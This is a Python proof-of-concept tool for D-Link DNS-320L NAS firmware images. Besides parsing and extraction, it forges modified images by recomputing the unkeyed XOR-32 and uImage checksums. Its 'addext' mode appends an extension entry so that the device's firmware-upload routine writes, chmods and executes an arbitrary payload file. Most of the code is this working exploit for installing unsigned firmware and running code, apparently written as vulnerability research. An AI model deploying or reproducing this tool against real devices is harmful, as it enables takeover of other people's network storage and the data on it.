#!/usr/bin/env python3
"""D-Link DNS-320L firmware image helper (B02-02, FW v1.09b06).

Image layout (all little-endian u32 unless noted):
    0x00  {offset, length} x 4      kernel, ramdisk, volume (squashfs), extra (default.tar.gz)
    0x20  checksum[4]                one XOR-32 per section (upload_firmware func @ 0xA47C)
    0x30  12-byte magic              55 aa "DNS320L" 00 55 aa   ("U\\xaaDNS320L\\0U\\xaa")
    0x3C  00 08 0b 01                colour / device id bytes (checked only on the rescue path)

The per-section checksum is the XOR of every 32-bit little-endian word of the section
(`eor r6, r6, ip` @ 0xA4E8).  It holds no secret, so anyone can re-stamp a modified image.

usage:
    fw_image.py parse   <image>
    fw_image.py extract <image> <outdir>            # kernel, ramdisk, volume, extra (+ XOR check)
    fw_image.py forge   <image> <new-image> [--marker TEXT]
                        # change the uImage name of the kernel section, keep the uImage CRCs
                        # valid, then recompute the four XOR-32 values
    fw_image.py break   <image> <new-image>         # same modification but WITHOUT re-stamping
    fw_image.py addext  <image> <new-image> <dir> <name> <chmod> <exec> <payload-file>
                        # forge + set header word +0x7C to an appended 96-byte extension entry;
                        # upload_firmware creates <dir>/<name> from the appended bytes, runs
                        # "chmod <chmod> <dir>/<name>" and, when <exec> is 1, system("<dir>/<name>")
"""
import struct
import sys
import zlib

MAGIC = b"\x55\xaaDNS320L\x00\x55\xaa"
NAMES = ("kernel", "ramdisk", "volume", "extra")


def xor32(buf):
    """The checksum loop of upload_firmware @ 0xA47C: fold 32-bit LE words with XOR."""
    if len(buf) % 4:
        raise ValueError("section length is not a multiple of 4")
    x = 0
    for (w,) in struct.iter_unpack("<I", buf):
        x ^= w
    return x & 0xFFFFFFFF


def parse(img):
    tbl = struct.unpack_from("<8I", img, 0)
    sums = struct.unpack_from("<4I", img, 0x20)
    secs = [tbl[2 * i:2 * i + 2] for i in range(4)]
    return secs, sums, img[0x30:0x3C]


def show(img):
    secs, sums, magic = parse(img)
    print("file size          : %d (0x%X)" % (len(img), len(img)))
    print("magic @0x30        : %s  (%s)" % (magic.hex(), "OK" if magic == MAGIC else "MISMATCH"))
    print("id bytes @0x3C     : %s" % img[0x3C:0x40].hex())
    for i, (off, ln) in enumerate(secs):
        calc = xor32(img[off:off + ln])
        print("section %-7s   : off=0x%08X len=0x%08X stored=0x%08X computed=0x%08X %s"
              % (NAMES[i], off, ln, sums[i], calc, "OK" if calc == sums[i] else "BAD"))
    return secs, sums


def uimage_crc(data):
    """Recompute the uImage header CRC after the 32-byte image name was edited."""
    hdr = bytearray(data[:64])
    struct.pack_into(">I", hdr, 4, 0)
    struct.pack_into(">I", hdr, 4, zlib.crc32(bytes(hdr)) & 0xFFFFFFFF)
    return bytes(hdr)


def modify(img, marker):
    """Attacker edit: rename the kernel uImage (header bytes 0x20..0x3F).  The data CRC of the
    uImage stays valid because only the header changed, so u-boot still accepts the image."""
    out = bytearray(img)
    koff = struct.unpack_from("<I", out, 0)[0]
    assert out[koff:koff + 4] == b"\x27\x05\x19\x56", "kernel section is not a uImage"
    old = bytes(out[koff + 0x20:koff + 0x40])
    name = marker.encode()[:32]
    out[koff + 0x20:koff + 0x40] = name.ljust(32, b"\x00")
    out[koff:koff + 64] = uimage_crc(out[koff:koff + 64])
    return out, old


def add_ext(img, directory, name, mode, execute, payload):
    """Extension table (upload_firmware 0xA8A4): header word +0x7C points to 96-byte entries
    {dir[32], name[32], chmod:u16 @0x40, execute:u8 @0x42, offset:u32 @0x50, length:u32 @0x54,
    xor:u32 @0x58, next:u32 @0x5C}; offsets are relative to the start of the image."""
    out = bytearray(img)
    blob = payload + b"\0" * (-len(payload) % 4)
    e = bytearray(0x60)
    e[0:len(directory)] = directory.encode()
    e[32:32 + len(name)] = name.encode()
    struct.pack_into("<H", e, 0x40, int(mode))
    e[0x42] = int(execute)
    struct.pack_into("<IIII", e, 0x50, len(out) + 0x60, len(blob), xor32(blob), 0)
    struct.pack_into("<I", out, 0x7C, len(out))
    return bytes(out) + bytes(e) + blob


def restamp(img):
    out = bytearray(img)
    secs, _, _ = parse(img)
    for i, (off, ln) in enumerate(secs):
        struct.pack_into("<I", out, 0x20 + 4 * i, xor32(bytes(out[off:off + ln])))
    return out


def main(argv):
    cmd = argv[1]
    img = open(argv[2], "rb").read()
    if cmd == "parse":
        show(img)
    elif cmd == "extract":
        secs, sums = show(img)
        for i, (off, ln) in enumerate(secs):
            open("%s/%s" % (argv[3], NAMES[i]), "wb").write(img[off:off + ln])
            print("wrote %s/%s (%d bytes)" % (argv[3], NAMES[i], ln))
    elif cmd in ("forge", "break"):
        marker = "GLM-POC unsigned firmware"
        if "--marker" in argv:
            marker = argv[argv.index("--marker") + 1]
        out, old = modify(img, marker)
        if cmd == "forge":
            out = restamp(out)
        open(argv[3], "wb").write(out)
        print("kernel uImage name: %r -> %r" % (old.rstrip(b"\x00"), marker.encode()))
        print("%s -> %s" % ("re-stamped XOR-32 checksums" if cmd == "forge"
                            else "checksums left UNCHANGED (negative control)", argv[3]))
        show(out)
    elif cmd == "addext":
        directory, name, mode, execute, payload = argv[4:9]
        out = add_ext(restamp(modify(img, "GLM-POC unsigned firmware")[0]), directory, name, mode,
                      execute, open(payload, "rb").read())
        open(argv[3], "wb").write(out)
        print("extension entry: dir=%s name=%s chmod=%s exec=%s payload=%s (%d bytes appended)"
              % (directory, name, mode, execute, payload, len(out) - len(img)))
        show(out)
    else:
        raise SystemExit(__doc__)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
